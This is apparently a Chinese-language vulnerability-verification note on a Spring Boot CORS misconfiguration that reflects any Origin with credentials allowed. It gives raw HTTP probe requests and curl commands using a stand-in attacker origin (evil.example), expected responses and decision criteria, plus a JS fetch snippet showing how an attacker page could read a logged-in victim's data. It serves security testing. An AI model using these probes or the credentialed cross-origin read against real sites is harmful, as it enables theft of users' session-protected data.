# Spring Boot 全局 CorsFilter 反射任意 Origin + Allow-Credentials:true

## 结论（一句话）
带任意 Origin 的 GET 命中即看两个头：`Access-Control-Allow-Origin` 是否逐字回显该 Origin，
且同一响应是否有 `Access-Control-Allow-Credentials: true`。两者同时成立 = 凭证型跨域读取通道；
错误响应（500）也带 ⇒ 全局过滤器级配置。

## 前置条件
- 目标可达，无需任何 Cookie / Token / 账号。
- 客户端必须直接出网：`curl --noproxy "*"`（Windows `curl.exe`），否则代理/TUN 可能改写 Origin。
- 判定"任意"必须换两个不同 Origin 各发一次，且做一次不带 Origin 的阴性对照。

## 复现请求（原始报文，可直接照抄）

### 1) 阳性：任意 Origin 被逐字回显，且允许携带凭据
```
GET / HTTP/1.1
Host: <TARGET>
Origin: https://evil.example
User-Agent: probe
Connection: close
```
期望响应：
```
HTTP/1.1 200
Content-Length: 0
Access-Control-Allow-Origin: https://evil.example
Access-Control-Allow-Credentials: true
Vary: Origin
Vary: Access-Control-Request-Method
Vary: Access-Control-Request-Headers
```
等价 curl：
```
curl.exe -sS --noproxy "*" -D - -o NUL \
  -H "Origin: https://evil.example" http://<TARGET>/
```

### 2) 预检被放行，方法按请求回显
```
OPTIONS / HTTP/1.1
Host: <TARGET>
Origin: https://evil.example
Access-Control-Request-Method: POST
User-Agent: probe
Connection: close
```
期望响应：
```
HTTP/1.1 200
Access-Control-Allow-Origin: https://evil.example
Access-Control-Allow-Credentials: true
Access-Control-Allow-Methods: POST
Allow: GET,HEAD,POST,PUT,PATCH,DELETE,OPTIONS
```

### 3) 全局性：错误响应也带同样的 CORS 头
```
GET /gateway HTTP/1.1
Host: <TARGET>
Origin: https://evil.example
User-Agent: probe
Connection: close
```
期望响应（业务 500，但 CORS 头先于业务结果下发）：
```
HTTP/1.1 500
Access-Control-Allow-Origin: https://evil.example
Access-Control-Allow-Credentials: true

{"timestamp":1794141968944,"status":500,"error":"Internal Server Error","path":"/gateway"}
```
说明：CORS 由全局过滤器施加，覆盖错误响应与所有路径，不是某个 handler 上的 `@CrossOrigin`。

### 4) 阴性对照：不带 Origin 不下发 ACAO
```
GET / HTTP/1.1
Host: <TARGET>
User-Agent: probe
Connection: close
```
期望：200、`Content-Length: 0`，**无** `Access-Control-Allow-Origin`、**无** `Access-Control-Allow-Credentials`。
若有固定 `Access-Control-Allow-Origin: *`，那是默认全局配置，不属于本条（且 `*` + credentials 浏览器会拒绝）。

## 判据汇总
| 现象 | 结论 |
|---|---|
| ACAO 逐字 == 我发的 Origin + ACAC: true | 成立（凭证型跨域读取通道） |
| 换第二个 Origin 后 ACAO 跟着变 | 确认为反射，非白名单 |
| 错误响应（500/401/404）也带这组头 | 全局过滤器级，覆盖面为全站 |
| 不带 Origin 时无 ACAO | 非固定 `*` 默认行为 |
| 只有 ACAO 无 ACAC: true | 只能读公开数据，危害降级 |

## 危害评估与升级条件
- 本靶仅探到两个映射：`/`（空 200）与 `/gateway/**`（恒 500 无业务体），
  未见任何 `Set-Cookie` 鉴权或返回业务数据的接口 ⇒ 无法构成实际数据窃取链，**定级 low**。
- 升级条件：出现「Cookie 会话鉴权 + 返回 JSON 业务数据」的接口（登录态 /me、订单、钱包、后台列表等）。
  此时攻击者页面即可：
```js
fetch("http://<TARGET>/api/me", {credentials: "include"})
  .then(r => r.text())
  .then(console.log);           // 受害者已登录 → 响应体可被第三方页面读取
```
- 若响应带 `Vary: Origin`（本例有），CDN 缓存投毒风险较低；缺 `Vary` 时要单独评估缓存污染。

## 失败 / 误判的常见原因
1. 本机全局代理 / fake-IP 改写了 Origin 与响应头 —— 必须 `--noproxy "*"`。
2. ACAO 恒为某个固定域 → 是 allowedOrigins 白名单，不是反射。
3. 只有 ACAO 没有 ACAC:true → 浏览器不会把带 Cookie 的响应交给脚本，危害不同。
4. 请求路径落到前置 WAF/CDN 的兜底页，看到的 CORS 头属于边缘节点而非后端应用。
5. 用 requests / selenium 时环境代理生效，需 `trust_env=False` / 显式禁用代理。